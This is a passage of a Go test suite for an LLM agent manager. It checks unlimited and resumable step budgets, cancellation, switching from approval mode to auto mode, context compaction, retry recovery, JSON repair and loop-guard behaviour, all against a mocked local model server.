			if len(body.Messages) >= 2 {
				promptsMu.Lock()
				prompts = append(prompts, body.Messages[1].Content)
				promptsMu.Unlock()
			}

			n := callNum.Add(1)
			w.Header().Set("Content-Type", "application/json")
			var content string
			if n <= 3 {
				content = mustJSON(t, map[string]any{
					"thought": "Continue multi-step investigation.",
					"plan":    "Run probe step",
					"action":  "tool",
					"tool":    "probe",
					"args":    map[string]any{"step": n},
				})
			} else {
				content = mustJSON(t, map[string]any{
					"thought": "All probes done.",
					"plan":    "Finish unlimited run",
					"action":  "finish",
					"summary": "Unlimited run completed cleanly after 3 probe steps.",
				})
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{
					{"message": map[string]any{"role": "assistant", "content": content}},
				},
				"usage": map[string]any{"prompt_tokens": 12, "completion_tokens": 8},
			})
		}))

		mgr, err := NewManager(t.TempDir())
		if err != nil {
			t.Fatalf("NewManager: %v", err)
		}
		attach(mgr.client)
		if _, err := mgr.UpsertProfile(ProviderConfig{
			ID:       "unlimited-prof",
			Name:     "Unlimited Test",
			Provider: ProviderOpenAICompat,
			BaseURL:  baseURL + "/v1",
			APIKey:   "sk-unlimited-test-1234567890",
			Model:    "gpt-4.1",
			Enabled:  true,
		}); err != nil {
			t.Fatalf("UpsertProfile: %v", err)
		}

		tools := []AgentToolSpec{{Name: "probe", Description: "Run probe"}}
		execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
			return "probe-ok", nil
		}

		sess, err := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-unlimited-finish",
			Goal:     "Investigate until done",
			Mode:     AgentModeAuto,
			MaxSteps: AgentMaxStepsUnlimited,
		}, tools, execTool, nil)
		if err != nil {
			t.Fatalf("RunAgent(unlimited): %v", err)
		}
		if sess.Status != AgentStatusCompleted {
			t.Fatalf("Status = %q, want %q", sess.Status, AgentStatusCompleted)
		}
		if sess.MaxSteps != AgentMaxStepsUnlimited {
			t.Fatalf("MaxSteps = %d, want %d", sess.MaxSteps, AgentMaxStepsUnlimited)
		}
		if len(sess.Steps) != 4 {
			t.Fatalf("len(Steps) = %d, want 4", len(sess.Steps))
		}
		if !strings.Contains(sess.FinalSummary, "Unlimited run completed") {
			t.Fatalf("unexpected FinalSummary: %q", sess.FinalSummary)
		}

		promptsMu.Lock()
		if len(prompts) != 4 {
			promptsMu.Unlock()
			t.Fatalf("captured %d prompts, want 4", len(prompts))
		}
		for i, p := range prompts {
			if !strings.Contains(p, "unlimited") {
				t.Errorf("prompt[%d] missing 'unlimited': %q", i, p)
			}
			if strings.Contains(p, "of -1") {
				t.Errorf("prompt[%d] leaked '-1' budget: %q", i, p)
			}
		}
		promptsMu.Unlock()

		// Reload from disk must preserve AgentMaxStepsUnlimited (-1).
		reloaded, err := mgr.GetAgentSession("case-unlimited-finish")
		if err != nil {
			t.Fatalf("GetAgentSession: %v", err)
		}
		if reloaded.MaxSteps != AgentMaxStepsUnlimited {
			t.Fatalf("reloaded MaxSteps = %d, want %d", reloaded.MaxSteps, AgentMaxStepsUnlimited)
		}
	})

	t.Run("cancel_stops_unlimited_loop_cleanly", func(t *testing.T) {
		startedTool := make(chan struct{})
		baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			content := mustJSON(t, map[string]any{
				"thought": "Run blocking tool in unlimited mode.",
				"plan":    "Invoke block_tool",
				"action":  "tool",
				"tool":    "block_tool",
			})
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{
					{"message": map[string]any{"role": "assistant", "content": content}},
				},
			})
		}))

		mgr, err := NewManager(t.TempDir())
		if err != nil {
			t.Fatalf("NewManager: %v", err)
		}
		attach(mgr.client)
		if _, err := mgr.UpsertProfile(ProviderConfig{
			ID:       "unlimited-cancel-prof",
			Name:     "Unlimited Cancel",
			Provider: ProviderOpenAICompat,
			BaseURL:  baseURL + "/v1",
			APIKey:   "sk-unlimited-cancel-1234567890",
			Model:    "gpt-4.1",
			Enabled:  true,
		}); err != nil {
			t.Fatalf("UpsertProfile: %v", err)
		}

		tools := []AgentToolSpec{{Name: "block_tool", Description: "Blocks until cancelled"}}
		execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
			select {
			case <-startedTool:
			default:
				close(startedTool)
			}
			<-ctx.Done()
			return "", ctx.Err()
		}

		var gotSess *AgentSession
		var gotErr error
		done := make(chan struct{})
		go func() {
			defer close(done)
			gotSess, gotErr = mgr.RunAgent(context.Background(), AgentRunRequest{
				CaseID:   "case-unlimited-cancel",
				Goal:     "Keep running until cancelled",
				Mode:     AgentModeAuto,
				MaxSteps: AgentMaxStepsUnlimited,
			}, tools, execTool, nil)
		}()

		select {
		case <-startedTool:
		case <-time.After(5 * time.Second):
			t.Fatal("timed out waiting for blocking tool to start")
		}

		if !mgr.CancelAgent("case-unlimited-cancel") {
			t.Fatal("expected CancelAgent to return true")
		}

		select {
		case <-done:
		case <-time.After(5 * time.Second):
			t.Fatal("timed out waiting for cancelled unlimited agent to exit")
		}

		if gotErr != nil {
			t.Fatalf("cancelled RunAgent returned error: %v", gotErr)
		}
		if gotSess == nil || gotSess.Status != AgentStatusPaused {
			t.Fatalf("cancelled unlimited session = %+v, want status=paused", gotSess)
		}
		if gotSess.MaxSteps != AgentMaxStepsUnlimited {
			t.Fatalf("cancelled unlimited MaxSteps = %d, want %d", gotSess.MaxSteps, AgentMaxStepsUnlimited)
		}
	})

	t.Run("step_mode_approval_preserves_unlimited", func(t *testing.T) {
		var callNum atomic.Int32
		baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			n := callNum.Add(1)
			w.Header().Set("Content-Type", "application/json")
			var content string
			if n == 1 {
				content = mustJSON(t, map[string]any{
					"thought": "Propose tool in step mode.",
					"plan":    "Run probe",
					"action":  "tool",
					"tool":    "probe",
				})
			} else {
				content = mustJSON(t, map[string]any{
					"thought": "Done after approved tool.",
					"plan":    "Finish",
					"action":  "finish",
					"summary": "Approved unlimited step completed.",
				})
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{
					{"message": map[string]any{"role": "assistant", "content": content}},
				},
			})
		}))

		mgr, err := NewManager(t.TempDir())
		if err != nil {
			t.Fatalf("NewManager: %v", err)
		}
		attach(mgr.client)
		if _, err := mgr.UpsertProfile(ProviderConfig{
			ID:       "unlimited-step-prof",
			Name:     "Unlimited Step",
			Provider: ProviderOpenAICompat,
			BaseURL:  baseURL + "/v1",
			APIKey:   "sk-unlimited-step-1234567890",
			Model:    "gpt-4.1",
			Enabled:  true,
		}); err != nil {
			t.Fatalf("UpsertProfile: %v", err)
		}

		tools := []AgentToolSpec{{Name: "probe", Description: "Probe"}}
		execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
			return "ok", nil
		}

		paused, err := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-unlimited-step",
			Goal:     "Approve in unlimited mode",
			Mode:     AgentModeStep,
			MaxSteps: AgentMaxStepsUnlimited,
		}, tools, execTool, nil)
		if err != nil {
			t.Fatalf("RunAgent: %v", err)
		}
		if paused.Status != AgentStatusAwaitingApproval || paused.MaxSteps != AgentMaxStepsUnlimited {
			t.Fatalf("unexpected awaiting_approval session: %+v", paused)
		}

		finished, err := mgr.ApproveAgentStep(context.Background(), "case-unlimited-step", true, tools, execTool, nil)
		if err != nil {
			t.Fatalf("ApproveAgentStep: %v", err)
		}
		if finished.Status != AgentStatusCompleted || finished.MaxSteps != AgentMaxStepsUnlimited || len(finished.Steps) != 2 {
			t.Fatalf("unexpected finished session after approval: %+v", finished)
		}
	})
}

func TestAgentResumeAfterHittingMaxSteps(t *testing.T) {
	runScenario := func(t *testing.T, resumeMaxSteps int, wantFinalMaxSteps int) {
		t.Helper()

		var callNum atomic.Int32
		var promptsMu sync.Mutex
		var prompts []string

		baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			var body struct {
				Messages []struct {
					Role    string `json:"role"`
					Content string `json:"content"`
				} `json:"messages"`
			}
			_ = json.NewDecoder(r.Body).Decode(&body)
			if len(body.Messages) >= 2 {
				promptsMu.Lock()
				prompts = append(prompts, body.Messages[1].Content)
				promptsMu.Unlock()
			}

			n := callNum.Add(1)
			w.Header().Set("Content-Type", "application/json")
			var content string
			switch n {
			case 1, 2, 3:
				content = mustJSON(t, map[string]any{
					"thought": "Gather evidence batch",
					"plan":    "Run inspect step",
					"action":  "tool",
					"tool":    "inspect",
					"args":    map[string]any{"n": n},
				})
			default:
				content = mustJSON(t, map[string]any{
					"thought": "All 3 tool steps done, ready to finish.",
					"plan":    "Produce final summary",
					"action":  "finish",
					"summary": "Resumed cleanly from step 3 and completed on step 4.",
				})
			}
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{
					{"message": map[string]any{"role": "assistant", "content": content}},
				},
				"usage": map[string]any{"prompt_tokens": 20, "completion_tokens": 10},
			})
		}))

		mgr, err := NewManager(t.TempDir())
		if err != nil {
			t.Fatalf("NewManager: %v", err)
		}
		attach(mgr.client)
		if _, err := mgr.UpsertProfile(ProviderConfig{
			ID:       "resume-prof",
			Name:     "Resume Test",
			Provider: ProviderOpenAICompat,
			BaseURL:  baseURL + "/v1",
			APIKey:   "sk-resume-test-1234567890",
			Model:    "gpt-4.1",
			Enabled:  true,
		}); err != nil {
			t.Fatalf("UpsertProfile: %v", err)
		}

		tools := []AgentToolSpec{{Name: "inspect", Description: "Inspect artifact"}}
		var toolCount atomic.Int32
		execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
			k := toolCount.Add(1)
			return "inspect-output-" + string(rune('0'+k)), nil
		}

		var eventsMu sync.Mutex
		var pausedMessages []string
		emit := func(ev AgentEvent) {
			if ev.Phase == AgentEventPaused {
				eventsMu.Lock()
				pausedMessages = append(pausedMessages, ev.Message)
				eventsMu.Unlock()
			}
		}

		// Phase 1: Run with MaxSteps: 2 -> must pause after step 2.
		first, err := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-resume-limit",
			Goal:     "Complete 3 tool steps and summarize",
			Mode:     AgentModeAuto,
			MaxSteps: 2,
		}, tools, execTool, emit)
		if err != nil {
			t.Fatalf("first RunAgent: %v", err)
		}
		if first.Status != AgentStatusPaused {
			t.Fatalf("first Status = %q, want %q", first.Status, AgentStatusPaused)
		}
		if len(first.Steps) != 2 {
			t.Fatalf("first len(Steps) = %d, want 2", len(first.Steps))
		}
		if first.PendingApproval != nil {
			t.Fatalf("expected nil PendingApproval on step-limit pause, got %+v", first.PendingApproval)
		}
		eventsMu.Lock()
		if len(pausedMessages) == 0 || !strings.Contains(pausedMessages[0], "Continue") || !strings.Contains(pausedMessages[0], "Unlimited") {
			t.Fatalf("expected helpful step-limit paused message, got %+v", pausedMessages)
		}
		eventsMu.Unlock()

		// Phase 2: Resume with empty FollowUp -> must grant new step budget and finish at step 4.
		resumed, err := mgr.RunAgent(context.Background(), AgentRunRequest{
			CaseID:   "case-resume-limit",
			Resume:   true,
			MaxSteps: resumeMaxSteps,
		}, tools, execTool, emit)
		if err != nil {
			t.Fatalf("resumed RunAgent: %v", err)
		}
		if resumed.Status != AgentStatusCompleted {
			t.Fatalf("resumed Status = %q, want %q", resumed.Status, AgentStatusCompleted)
		}
		if len(resumed.Steps) != 4 {
			t.Fatalf("resumed len(Steps) = %d, want 4", len(resumed.Steps))
		}
		if resumed.MaxSteps != wantFinalMaxSteps {
			t.Fatalf("resumed MaxSteps = %d, want %d", resumed.MaxSteps, wantFinalMaxSteps)
		}
		if resumed.Steps[0].Index != 1 || !resumed.Steps[0].Cached ||
			resumed.Steps[1].Index != 2 || !resumed.Steps[1].Cached ||
			resumed.Steps[2].Index != 3 || resumed.Steps[2].Cached ||
			resumed.Steps[3].Index != 4 || resumed.Steps[3].Cached {
			t.Fatalf("unexpected resumed steps metadata: %+v", resumed.Steps)
		}
		if !strings.Contains(resumed.FinalSummary, "Resumed cleanly from step 3") {
			t.Fatalf("unexpected resumed FinalSummary: %q", resumed.FinalSummary)
		}
		if toolCount.Load() != 3 {
			t.Fatalf("toolCount = %d, want 3", toolCount.Load())
		}

		if resumeMaxSteps == AgentMaxStepsUnlimited {
			promptsMu.Lock()
			if len(prompts) < 4 || !strings.Contains(prompts[2], "unlimited") || !strings.Contains(prompts[3], "unlimited") {
				t.Fatalf("expected resumed unlimited prompts to render 'unlimited', got %+v", prompts)
			}
			promptsMu.Unlock()
		}
	}

	t.Run("resume_with_finite_batch", func(t *testing.T) {
		runScenario(t, 2, 4)
	})
	t.Run("resume_switching_to_unlimited", func(t *testing.T) {
		runScenario(t, AgentMaxStepsUnlimited, AgentMaxStepsUnlimited)
	})
}

func TestAgentSwitchModeApproveHandsFree(t *testing.T) {
	var callNum atomic.Int32
	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n := callNum.Add(1)
		w.Header().Set("Content-Type", "application/json")
		var content string
		switch n {
		case 1:
			content = mustJSON(t, map[string]any{
				"thought": "Step 1: check device.",
				"plan":    "Run step_one",
				"action":  "tool",
				"tool":    "step_one",
			})
		case 2:
			content = mustJSON(t, map[string]any{
				"thought": "Step 2: run hook without pausing in auto mode.",
				"plan":    "Run step_two",
				"action":  "tool",
				"tool":    "step_two",
			})
		default:
			content = mustJSON(t, map[string]any{
				"thought": "Both tools ran cleanly.",
				"plan":    "Finish",
				"action":  "finish",
				"summary": "Switched to auto mode and completed both tools hands-free.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{
				{"message": map[string]any{"role": "assistant", "content": content}},
			},
			"usage": map[string]any{"prompt_tokens": 10, "completion_tokens": 10},
		})
	}))

	mgr, err := NewManager(t.TempDir())
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	attach(mgr.client)
	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "switch-prof",
		Name:     "Switch Test",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-switch-test-1234567890",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}

	if err := mgr.SwitchAgentMode("../escape", AgentModeAuto); err == nil {
		t.Fatalf("expected error on path traversal in SwitchAgentMode")
	}

	tools := []AgentToolSpec{
		{Name: "step_one", Description: "First tool"},
		{Name: "step_two", Description: "Second tool"},
	}
	var toolCalls atomic.Int32
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		toolCalls.Add(1)
		return call.Tool + "-ok", nil
	}

	// Start in step mode -> pauses before step_one.
	paused, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-switch-auto",
		Goal:     "Run two tools",
		Mode:     AgentModeStep,
		MaxSteps: 6,
	}, tools, execTool, nil)
	if err != nil {
		t.Fatalf("RunAgent(step): %v", err)
	}
	if paused.Status != AgentStatusAwaitingApproval || paused.PendingApproval == nil || paused.PendingApproval.Tool != "step_one" {
		t.Fatalf("expected awaiting_approval for step_one, got %+v", paused)
	}

	// Switch session to auto mode while paused, then approve step_one -> step_two must run without pausing!
	if err := mgr.SwitchAgentMode("case-switch-auto", AgentModeAuto); err != nil {
		t.Fatalf("SwitchAgentMode: %v", err)
	}
	finished, err := mgr.ApproveAgentStep(context.Background(), "case-switch-auto", true, tools, execTool, nil)
	if err != nil {
		t.Fatalf("ApproveAgentStep: %v", err)
	}
	if finished.Status != AgentStatusCompleted {
		t.Fatalf("Status = %q, want %q", finished.Status, AgentStatusCompleted)
	}
	if finished.Mode != AgentModeAuto {
		t.Fatalf("Mode = %q, want %q", finished.Mode, AgentModeAuto)
	}
	if toolCalls.Load() != 2 {
		t.Fatalf("expected both tools to execute hands-free, got %d calls", toolCalls.Load())
	}
	if len(finished.Steps) != 3 {
		t.Fatalf("len(Steps) = %d, want 3", len(finished.Steps))
	}
}

func TestAgentRollingCompactionBoundedPrompt(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	mgr.agent.retryBaseDelay = 5 * time.Millisecond
	mgr.agent.retryMaxDelay = 20 * time.Millisecond
	mgr.agent.compactionKeepRecent = 2
	mgr.agent.compactionCharThreshold = 1500

	var (
		mu             sync.Mutex
		agentPrompts   []string
		compactionHits int
		turn           int
	)

	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		var sysPrompt, userPrompt string
		for _, m := range body.Messages {
			if m.Role == "system" {
				sysPrompt += m.Content
			} else if m.Role == "user" {
				userPrompt += m.Content
			}
		}

		w.Header().Set("Content-Type", "application/json")
		if strings.Contains(sysPrompt, "working-memory compactor") {
			mu.Lock()
			compactionHits++
			mu.Unlock()
			content := mustJSON(t, map[string]any{
				"summary":         "Compacted earlier probe steps; JNI_OnLoad verified at 0x2200.",
				"confirmed_facts": []string{"JNI_OnLoad at 0x2200"},
				"artifact_paths":  []string{"/tmp/libsign.so"},
				"open_questions":  []string{"Finish final summary"},
			})
			_ = json.NewEncoder(w).Encode(map[string]any{
				"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
				"usage":   map[string]any{"prompt_tokens": 20, "completion_tokens": 15},
			})
			return
		}

		mu.Lock()
		turn++
		curTurn := turn
		agentPrompts = append(agentPrompts, userPrompt)
		mu.Unlock()

		var content string
		if curTurn <= 5 {
			content = mustJSON(t, map[string]any{
				"thought": "Run step tool",
				"plan":    "Probe chunk",
				"action":  "tool",
				"tool":    "probe_chunk",
				"args":    map[string]any{"n": curTurn},
			})
		} else {
			content = mustJSON(t, map[string]any{
				"thought": "Done after compaction",
				"plan":    "Finish",
				"action":  "finish",
				"summary": "Completed with rolling compaction.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
			"usage":   map[string]any{"prompt_tokens": 30, "completion_tokens": 20},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-compact",
		Name:     "Compact",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-compact-test-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-compact")

	var compactedEvents atomic.Int32
	tools := []AgentToolSpec{{Name: "probe_chunk", Description: "Returns a large diagnostic payload"}}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		return "CHUNK-" + strings.Repeat("X", 900), nil
	}

	sess, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-agent-compact",
		Goal:     "Verify rolling compaction keeps prompt bounded",
		Mode:     AgentModeAuto,
		MaxSteps: 10,
	}, tools, execTool, func(ev AgentEvent) {
		if ev.Phase == AgentEventCompacted {
			compactedEvents.Add(1)
		}
	})
	if err != nil {
		t.Fatalf("RunAgent: %v", err)
	}
	if sess.Status != AgentStatusCompleted {
		t.Fatalf("Status = %q, want completed", sess.Status)
	}
	if sess.CompactionCount < 1 || sess.WorkingMemory == nil || sess.WorkingMemory.CompactedUpToStep < 1 {
		t.Fatalf("expected compaction to fire and persist WorkingMemory, got count=%d wm=%+v", sess.CompactionCount, sess.WorkingMemory)
	}
	if compactedEvents.Load() < 1 {
		t.Fatalf("expected at least 1 AgentEventCompacted event, got %d", compactedEvents.Load())
	}

	mu.Lock()
	lastPrompt := agentPrompts[len(agentPrompts)-1]
	hits := compactionHits
	mu.Unlock()
	if hits < 1 {
		t.Fatalf("expected LLM compaction call, got %d", hits)
	}
	if !strings.Contains(lastPrompt, "Working Memory") || !strings.Contains(lastPrompt, "JNI_OnLoad verified at 0x2200") {
		t.Fatalf("expected final prompt to inject WorkingMemory, got:\n%s", lastPrompt)
	}
	if strings.Contains(lastPrompt, "- Step #1 [") {
		t.Fatalf("expected compacted Step #1 to be omitted from verbatim Recent Steps, got:\n%s", lastPrompt)
	}

	// Reload from disk to confirm WorkingMemory and CompactionCount persisted.
	reloaded, err := mgr.GetAgentSession("case-agent-compact")
	if err != nil {
		t.Fatalf("GetAgentSession: %v", err)
	}
	if reloaded.CompactionCount != sess.CompactionCount || reloaded.WorkingMemory == nil || reloaded.WorkingMemory.CompactedUpToStep != sess.WorkingMemory.CompactedUpToStep {
		t.Fatalf("reloaded WorkingMemory mismatch: got count=%d wm=%+v", reloaded.CompactionCount, reloaded.WorkingMemory)
	}
}

func TestAgentTransientRetryRecovery(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	mgr.agent.retryBaseDelay = 5 * time.Millisecond
	mgr.agent.retryMaxDelay = 20 * time.Millisecond

	var calls atomic.Int32
	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n := calls.Add(1)
		if n == 1 {
			w.Header().Set("Retry-After", "0")
			http.Error(w, "rate limited", http.StatusTooManyRequests)
			return
		}
		if n == 2 {
			http.Error(w, "upstream unavailable", http.StatusServiceUnavailable)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		content := mustJSON(t, map[string]any{
			"thought": "Recovered cleanly",
			"plan":    "Finish",
			"action":  "finish",
			"summary": "Recovered after 429 and 503.",
		})
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
			"usage":   map[string]any{"prompt_tokens": 12, "completion_tokens": 10},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-retry",
		Name:     "Retry",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-retry-test-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-retry")

	var retryEvents atomic.Int32
	sess, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-agent-retry",
		Goal:     "Survive transient 429 and 503",
		Mode:     AgentModeAuto,
		MaxSteps: 4,
	}, []AgentToolSpec{{Name: "noop", Description: "noop"}}, nil, func(ev AgentEvent) {
		if ev.Phase == AgentEventRetrying {
			retryEvents.Add(1)
		}
	})
	if err != nil {
		t.Fatalf("RunAgent failed on transient errors: %v", err)
	}
	if sess.Status != AgentStatusCompleted || sess.FinalSummary != "Recovered after 429 and 503." {
		t.Fatalf("unexpected session after retry recovery: %+v", sess)
	}
	if sess.RetryCount != 2 || retryEvents.Load() != 2 {
		t.Fatalf("expected 2 retries and 2 retrying events, got retryCount=%d events=%d", sess.RetryCount, retryEvents.Load())
	}
}

func TestAgentJSONSelfHealingRepairTurn(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}
	mgr.agent.retryBaseDelay = 5 * time.Millisecond

	var calls atomic.Int32
	var sawRepairPrompt atomic.Bool
	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		for _, m := range body.Messages {
			if m.Role == "user" && strings.Contains(m.Content, "not a valid JSON decision object") {
				sawRepairPrompt.Store(true)
			}
		}

		n := calls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		var content string
		switch n {
		case 1:
			// Truncated JSON — must trigger repair turn, NOT silent finish!
			content = `{"thought": "calling tool", "action": "tool", "tool": "inspect_sym", "args": {"name": "JNI_`
		case 2:
			// Repaired valid JSON tool call
			content = mustJSON(t, map[string]any{
				"thought": "Repaired tool decision",
				"plan":    "Inspect JNI_OnLoad",
				"action":  "tool",
				"tool":    "inspect_sym",
				"args":    map[string]any{"name": "JNI_OnLoad"},
			})
		default:
			content = mustJSON(t, map[string]any{
				"thought": "Tool output verified",
				"plan":    "Finish",
				"action":  "finish",
				"summary": "Repaired JSON executed inspect_sym successfully.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
			"usage":   map[string]any{"prompt_tokens": 10, "completion_tokens": 8},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-repair",
		Name:     "Repair",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-repair-test-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-repair")

	var toolExecuted atomic.Bool
	tools := []AgentToolSpec{{Name: "inspect_sym", Description: "Inspect symbol"}}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		toolExecuted.Store(true)
		return "JNI_OnLoad @ 0x1040", nil
	}

	sess, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-agent-repair",
		Goal:     "Self-heal truncated JSON",
		Mode:     AgentModeAuto,
		MaxSteps: 5,
	}, tools, execTool, nil)
	if err != nil {
		t.Fatalf("RunAgent: %v", err)
	}
	if !sawRepairPrompt.Load() {
		t.Fatal("expected JSON repair prompt to be sent on truncated output")
	}
	if !toolExecuted.Load() {
		t.Fatal("expected repaired tool call to execute instead of silent finish")
	}
	if sess.Status != AgentStatusCompleted || sess.FinalSummary != "Repaired JSON executed inspect_sym successfully." {
		t.Fatalf("unexpected session after JSON repair: %+v", sess)
	}
}

func TestAgentToolLoopGuardPivotInjection(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	var calls atomic.Int32
	var sawLoopGuardHint atomic.Bool
	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		for _, m := range body.Messages {
			if m.Role == "user" && strings.Contains(m.Content, "LoopGuard triggered") {
				sawLoopGuardHint.Store(true)
			}
		}

		n := calls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		var content string
		if n <= 2 {
			// Repeat identical failing tool call twice -> triggers ToolLoopGuard!
			content = mustJSON(t, map[string]any{
				"thought": "Try flaky tool",
				"plan":    "Call flaky_tool",
				"action":  "tool",
				"tool":    "flaky_tool",
				"args":    map[string]any{"target": "bad"},
			})
		} else {
			content = mustJSON(t, map[string]any{
				"thought": "Pivoting after LoopGuard warning",
				"plan":    "Finish with pivot summary",
				"action":  "finish",
				"summary": "Pivoted cleanly after LoopGuard.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
			"choices": []map[string]any{{"message": map[string]any{"role": "assistant", "content": content}}},
		})
	}))
	attach(mgr.client)

	if _, err := mgr.UpsertProfile(ProviderConfig{
		ID:       "p-loop",
		Name:     "Loop",
		Provider: ProviderOpenAICompat,
		BaseURL:  baseURL + "/v1",
		APIKey:   "sk-loop-test-123456",
		Model:    "gpt-4.1",
		Enabled:  true,
	}); err != nil {
		t.Fatalf("UpsertProfile: %v", err)
	}
	_ = mgr.SetActiveProfile("p-loop")

	tools := []AgentToolSpec{{Name: "flaky_tool", Description: "Always fails"}}
	execTool := func(ctx context.Context, call AgentToolCall) (string, error) {
		return "", errors.New("connection refused")
	}

	sess, err := mgr.RunAgent(context.Background(), AgentRunRequest{
		CaseID:   "case-agent-loopguard",
		Goal:     "Trigger LoopGuard and pivot",
		Mode:     AgentModeAuto,
		MaxSteps: 5,
	}, tools, execTool, nil)
	if err != nil {
		t.Fatalf("RunAgent: %v", err)
	}
	if !sawLoopGuardHint.Load() {
		t.Fatal("expected LoopGuard pivot hint to be injected into Turn 3 prompt")
	}
	if sess.Status != AgentStatusCompleted {
		t.Fatalf("Status = %q, want completed", sess.Status)
	}
}

func TestAgentLiveSteeringAndPausedSteering(t *testing.T) {
	capDir := t.TempDir()
	mgr, err := NewManager(capDir)
	if err != nil {
		t.Fatalf("NewManager: %v", err)
	}

	inTool := make(chan struct{})
	releaseTool := make(chan struct{})
	var calls atomic.Int32
	var sawLiveSteering atomic.Bool

	baseURL, attach := startLocalHTTPTestServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		for _, m := range body.Messages {
			if m.Role == "user" && strings.Contains(m.Content, "Focus on AES-CBC IV at 0x9900") {
				sawLiveSteering.Store(true)
			}
		}

		n := calls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		var content string
		if n == 1 {
			content = mustJSON(t, map[string]any{
				"thought": "Start first tool",
				"plan":    "Run wait_tool",
				"action":  "tool",
				"tool":    "wait_tool",
			})
		} else {
			content = mustJSON(t, map[string]any{
				"thought": "Followed operator steering",
				"plan":    "Finish",
				"action":  "finish",
				"summary": "Verified AES-CBC IV at 0x9900 per live steering.",
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{
